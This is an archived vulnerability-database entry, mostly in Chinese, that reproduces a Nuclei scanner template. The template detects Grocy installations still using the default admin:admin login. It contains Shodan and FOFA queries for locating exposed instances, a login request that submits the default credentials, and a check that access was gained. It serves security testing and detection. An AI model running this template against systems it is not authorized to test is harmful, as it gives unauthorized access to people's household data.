---
title: 'grocy-default-login: Grocy - Default Admin Credentials'
cve: ''
severity: 高危
type: ''
vendor: grocy
product: Grocy
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/grocy/grocy-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Va4nSgwl1PfPuIKT88XUW10njfoTJcKlme4IY2gh5q_iVQvCCl8CjjPWwUmxWiKpVPAbtoiRwk52DJeG9F0evBT--rrY_YY
references:
- https://pentest-tools.com/vulnerabilities-exploits/grocy-default-admin-credentials_29106
- https://homelabos.com/docs/software/grocy/
- https://coolify.io/docs/services/grocy
- https://github.com/hassio-addons/addon-grocy/blob/master/grocy/DOCS.md
- https://docs.linuxserver.io/images/docker-grocy/
- https://github.com/grocy/grocy-docker/issues/34
- https://mariushosting.com/how-to-install-grocy-on-your-synology-nas/
- https://github.com/grocy/docs/blob/master/tutorials/setup.md
- https://s4e.io/tools/grocy-default-admin-credentials-scanner
- https://www.reddit.com/r/grocy/comments/cd0ef2/default_user_account_for_grocydocker/
---

# grocy-default-login: Grocy - Default Admin Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Va4nSgwl1PfPuIKT88XUW10njfoTJcKlme4IY2gh5q_iVQvCCl8CjjPWwUmxWiKpVPAbtoiRwk52DJeG9F0evBT--rrY_YY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Grocy
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Detected Grocy was found using default credentials admin:admin.Successful authentication grants full access to the household management platform including all stock data, chores, recipes, and user settings.

## PoC

```yaml
id: grocy-default-login

info:
  name: Grocy - Default Admin Credentials
  author: 0x_Akoko
  severity: high
  description: |
   Detected Grocy was found using default credentials admin:admin.Successful authentication grants full access to the household management platform including all stock data, chores, recipes, and user settings.
  reference:
    - https://github.com/grocy/grocy
    - https://docs.linuxserver.io/images/docker-grocy/
  metadata:
    verified: true
    max-request: 3
    vendor: grocy
    product: grocy
    shodan-query: 'http.title:"grocy"'
    fofa-query: 'title="grocy" || body="grocy-version"'
  tags: default-login,grocy,auth

variables:
  username: "admin"
  password: "admin"

flow: http(1) && http(2) && http(3)

http:
  - raw:
      - |
        GET /login HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 200'
          - 'contains_all(to_lower(body), "grocy", "username", "password")'
        condition: and

  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Accept: text/html

        username={{username}}&password={{password}}

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 302'
          - '!contains(to_lower(header), "/login")'
        condition: and

  - raw:
      - |
        GET /stockoverview HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(to_lower(body), "stock overview", "grocy")'
        condition: and
# digest: 4b0a00483046022100ec135fc82b2b83a18fedcedb0fcb250900fc26b843ca1f4e8f3b333b3294828e022100891cf2ecd4e7496c891919116fa94f622f23be7420b1d7cdd4b9b7e8dbe79004:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_grocy-default-login-grocy-default-admin-credentials.yaml`](../../pocs/2026/2026_grocy-default-login-grocy-default-admin-credentials.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/grocy/grocy-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/grocy-default-admin-credentials_29106
- https://homelabos.com/docs/software/grocy/
- https://coolify.io/docs/services/grocy
- https://github.com/hassio-addons/addon-grocy/blob/master/grocy/DOCS.md
- https://docs.linuxserver.io/images/docker-grocy/
- https://github.com/grocy/grocy-docker/issues/34
- https://mariushosting.com/how-to-install-grocy-on-your-synology-nas/
- https://github.com/grocy/docs/blob/master/tutorials/setup.md
- https://s4e.io/tools/grocy-default-admin-credentials-scanner
- https://www.reddit.com/r/grocy/comments/cd0ef2/default_user_account_for_grocydocker/
